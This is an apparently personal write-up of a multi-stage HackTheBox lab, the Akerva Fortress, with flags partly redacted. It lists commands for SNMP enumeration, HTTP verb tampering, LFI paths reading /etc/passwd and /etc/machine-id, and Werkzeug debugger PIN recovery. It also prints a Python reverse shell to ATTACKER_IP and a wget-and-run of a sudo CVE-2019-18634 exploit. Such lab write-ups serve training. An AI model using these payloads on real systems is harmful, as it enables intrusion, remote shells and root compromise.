# HackTheBox Fortress — Akerva

**Target:** `10.13.37.11`
**Difficulty:** Advanced (Multi-Stage)
**Objective:** Capture all 8 flags through a chained exploitation path

## About Fortresses

Fortresses on HackTheBox are advanced lab environments distinct from standard machines. Rather than a single root flag, a Fortress presents a full attack chain across one or more hosts, requiring the player to progress through a series of independent flags — each testing a different vulnerability class or technique, from misconfigurations and information disclosure to remote code execution and privilege escalation.

This writeup documents my full solve of the **Akerva** Fortress, created by Akerva (@lydericlefebvre), covering all 8 flags.

---

## Table of Contents

1. [Recon](#recon)
2. [Flag 1 — Plain Sight](#flag-1--plain-sight)
3. [Flag 2 — Take a Look Around](#flag-2--take-a-look-around)
4. [Flag 3 — Dead Poets](#flag-3--dead-poets)
5. [Flag 4 — Now You See Me](#flag-4--now-you-see-me)
6. [Flag 5 — Open Book](#flag-5--open-book)
7. [Flag 6 — Say Friend and Enter](#flag-6--say-friend-and-enter)
8. [Flag 7 — Super Mushroom](#flag-7--super-mushroom)
9. [Flag 8 — Little Secret](#flag-8--little-secret)
10. [Summary](#summary)

---

## Recon

> **Note:** Flags and credentials in this writeup are partially redacted. The methodology is complete and reproducible — use it to solve the box yourself rather than copy-pasting answers.

Started with a standard service scan:

```bash
nmap -sC -sV -Pn 10.13.37.11
```

Three open ports were identified:

| Port | Service |
|------|---------|
| 22   | SSH |
| 80   | HTTP |
| 5000 | HTTP (Werkzeug) |

---

## Flag 1 — Plain Sight

Browsing to `http://10.13.37.11/` reveals a WordPress site titled *"Root of the Universe."* Inspecting the page source (View Source) exposes an HTML comment left by the developer, disclosing the first flag directly.

**Lesson:** Never trust that HTML comments are stripped from production code — always check source before deeper enumeration.

```
Flag 1: AKERVA{Ikn******************ts}
```

---

## Flag 2 — Take a Look Around

A UDP scan revealed SNMP was exposed with a misconfigured, guessable community string:

```bash
sudo nmap -sU 10.13.37.11
```

Enumerated it using any of the following:

```bash
# Metasploit
use auxiliary/scanner/snmp/snmp_enum
set RHOSTS 10.13.37.11
run

# snmp-check
snmp-check -c public -v 2c 10.13.37.11 -d

# Raw SNMP walk
perl /usr/share/doc/libnet-snmp-perl/examples/snmpwalk.pl -v 1 -c public 10.13.37.11
```

The SNMP output leaked process and filesystem details, including the flag.

```
Flag 2: AKERVA{IkN**********************nS}
```

---

## Flag 3 — Dead Poets

SNMP enumeration also revealed two interesting filesystem paths:

```
/dev/space_dev.py
/var/www/html/scripts/backup_every_17minutes.sh
```

Attempting to fetch the backup script normally over `GET` returned a restricted response. Switching the HTTP verb bypassed the restriction — a classic **HTTP Verb Tampering** flaw:

```bash
curl -X POST http://10.13.37.11/scripts/backup_every_17minutes.sh
```

This returned the script contents, including the flag.

```
Flag 3: AKERVA{IKN*****************==}
```

---

## Flag 4 — Now You See Me

Analyzing the retrieved `backup_every_17minutes.sh` script showed that it:

1. Zips the website's contents into a backup file every 17 minutes.
2. Names the file `backup_<timestamp>.zip`.
3. Stores it under `/backups/` on the web server, with the filename changing every cycle (1020 seconds).

To predict the filename, the server's current time was needed. It was pulled from the HTTP response headers:

```bash
curl -I http://10.13.37.11
# Date: Tue, 30 Jun 2026 19:51:44 GMT
```

Backups run on a 17-minute (1020s) cycle, so the exact minute/second couldn't be known in advance — but the filename format itself was predictable. Rounding up to the next full hour as a starting point gives a countdown of about 8 minutes from the observed time to `20:00:00`, so the filename should look something like:

```
backup_20260630200000.zip
```

Only the last 4 digits (`MMSS`) were uncertain. A wordlist was generated and brute-forced with `ffuf`:

```bash
crunch 4 4 0123456789 -o wordlist.txt

ffuf -u http://10.13.37.11/backups/backup_2026063020FUZZ.zip \
     -w wordlist.txt -fc 404
```

Once the correct filename was identified, the archive was downloaded:

```bash
wget http://10.13.37.11/backups/backup_2026063020{4525}.zip
# (without the curly braces)
```

Inside the archive, `space_dev.py` contained hardcoded credentials for a user `aas`, along with the flag.

```
Flag 4: AKERVA{1kn**********************$$}
```

---

## Flag 5 — Open Book

Using the credentials recovered from `space_dev.py`, I logged into an application that presented only a "Hello World" message — nothing else visible on the surface.

Directory brute-forcing exposed hidden endpoints:

```bash
ffuf -u http://10.13.37.11:5000/FUZZ \
     -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
     -fc 404
```

Results:

| Path | Status | Notes |
|------|--------|-------|
| `/console` | 200 | Werkzeug debug console (PIN protected) |
| `/download` | 401 | Requires auth |
| `/file` | 401 | Requires auth |

Reviewing `space_dev.py` revealed the `/file` route accepted a `filename` parameter with no path sanitization — a classic **Local File Inclusion (LFI)**:

```
http://10.13.37.11:5000/file?filename=../../../../../etc/passwd
http://10.13.37.11:5000/file?filename=../../../../../home/aas/flag.txt
```

```
Flag 5: AKERVA{IKN*********_}
```

---

## Flag 6 — Say Friend and Enter

Nmap had already fingerprinted port 5000 as **Werkzeug httpd 0.16.0 (Python 2.7.15+)**. The `/console` endpoint was the Werkzeug interactive debugger, protected by a PIN.

Werkzeug derives this PIN deterministically from several machine-specific values, which is a well-documented weakness. The exploit script used here is credited to **daehee.com**:

- https://www.daehee.com/werkzeug-console-pin-exploit/

Using the LFI from Flag 5, the required system values were pulled directly from the target:

```
/sys/class/net/ens33/address   → MAC address
/etc/machine-id                → machine ID
```

Retrieved values:

```
machine-id: [redacted]
MAC:        [redacted]
```

The MAC address had to be converted to its decimal representation for the PIN algorithm:

```python
>>> print(0x5056b93cf8)   # example conversion, values redacted above
345052364024
```

#### What I changed in the exploit script

The public script needed a few target-specific tweaks before it would work against this box:

- `username` → set to `aas`
- `modname` → set to `flask.app`
- `classname` → set to `Flask`
- `filename` (app path) → set to `/usr/local/lib/python2.7/dist-packages/flask/app.pyc`

The last one is the key gotcha: the default script assumes the Flask source lives at `app.py`, but on this target only the **compiled bytecode** file exists at that path — `app.pyc`, not `app.py`. Pointing the script at the `.pyc` instead of the `.py` is what actually got the PIN to compute correctly.

These values were plugged into the modified exploit script, which reconstructed the debugger PIN:

```bash
python exploit.py
# PIN recovered — used to unlock /console
```

With console access, a reverse shell was triggered via the debugger's Python execution context:

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("ATTACKER_IP",1234))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
```

Listener:

```bash
nc -lnvp 1234
```

Upgraded to a full TTY:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

```
aas@Leakage:~$ whoami
aas
aas@Leakage:~$ hostname
Leakage
```

The flag was sitting in a hidden file in the home directory:

```bash
cat .hiddenflag.txt
```

```
Flag 6: AKERVA{IkN**********************de!}
```

---

## Flag 7 — Super Mushroom

Checking the local `sudo` version on the box:

```bash
sudo --version
# Sudo version 1.8.21p2
```

This version is vulnerable to **CVE-2019-18634** (sudo stack-buffer-overflow via `pwfeedback`). A public PoC was used:

- https://github.com/saleemrashid/sudo-cve-2019-18634/

Compiled locally and served to the target:

```bash
gcc -o sudo sudo.c
python3 -m http.server 80
```

Pulled and executed on the victim:

```bash
wget http://ATTACKER_IP/sudo
./sudo
```

This yielded a root shell:

```bash
python -c "import pty;pty.spawn('/bin/bash')"
cd /root
cat root.txt
```

```
Flag 7: AKERVA{IkN***********kS!}
```

---

## Flag 8 — Little Secret

A note left on the box, `secured_note.md`, contained a Base64-encoded blob and a signature:

```
GOAHGHEEGSAEEHACEGULREPEEECEOKMKERFSESFRLKERUKTSVPMSSNHSKRFFAGIAPVETCNMDLVFHDAOGFLAFGSKEULMVOOWWCAHCRFVVNVHVCMSYELSPMIHHMODAUKHE

@AKERVA_FR | @lydericlefebvre
```

The port 80 landing page contained a hint pointing toward a **Vigenère cipher**. Standard decoding attempts against the full alphabet failed, which suggested some letters were deliberately excluded from the cipher alphabet.

Testing systematically showed `B, J, Q, X, Z` were missing, giving a reduced alphabet:

```
ACDEFGHIKLMNOPRSTUVWY
```

Decoding with this custom alphabet against [dcode.fr's Vigenère tool](https://www.dcode.fr/vigenere-cipher), the key **`ILOVESPACE`** produced a fully readable plaintext:

```
WELL DONE FOR SOLVING THIS CHALLENGE YOU CAN SEND YOUR RESUME
HERE AT RECRUTEMENT AKERVA COM AND VALIDATE THE LAST FLAG WITH
AKERV********************
```

```
Flag 8: AKERVA{IKN***************RE}
```

---

## Summary

| # | Flag Name | Technique |
|---|-----------|-----------|
| 1 | Plain Sight | HTML source disclosure |
| 2 | Take a Look Around | SNMP misconfiguration |
| 3 | Dead Poets | HTTP verb tampering |
| 4 | Now You See Me | Predictable filename / brute-force |
| 5 | Open Book | Local File Inclusion (LFI) |
| 6 | Say Friend and Enter | Werkzeug debug PIN bypass → RCE |
| 7 | Super Mushroom | CVE-2019-18634 (sudo pwfeedback overflow) |
| 8 | Little Secret | Custom-alphabet Vigenère cipher |

This Fortress was a great end-to-end exercise covering reconnaissance, web misconfigurations, file inclusion, debugger exploitation, and local privilege escalation — solid practice ahead of the **CPTS** exam.

---

*Writeup by pr1m4l.*
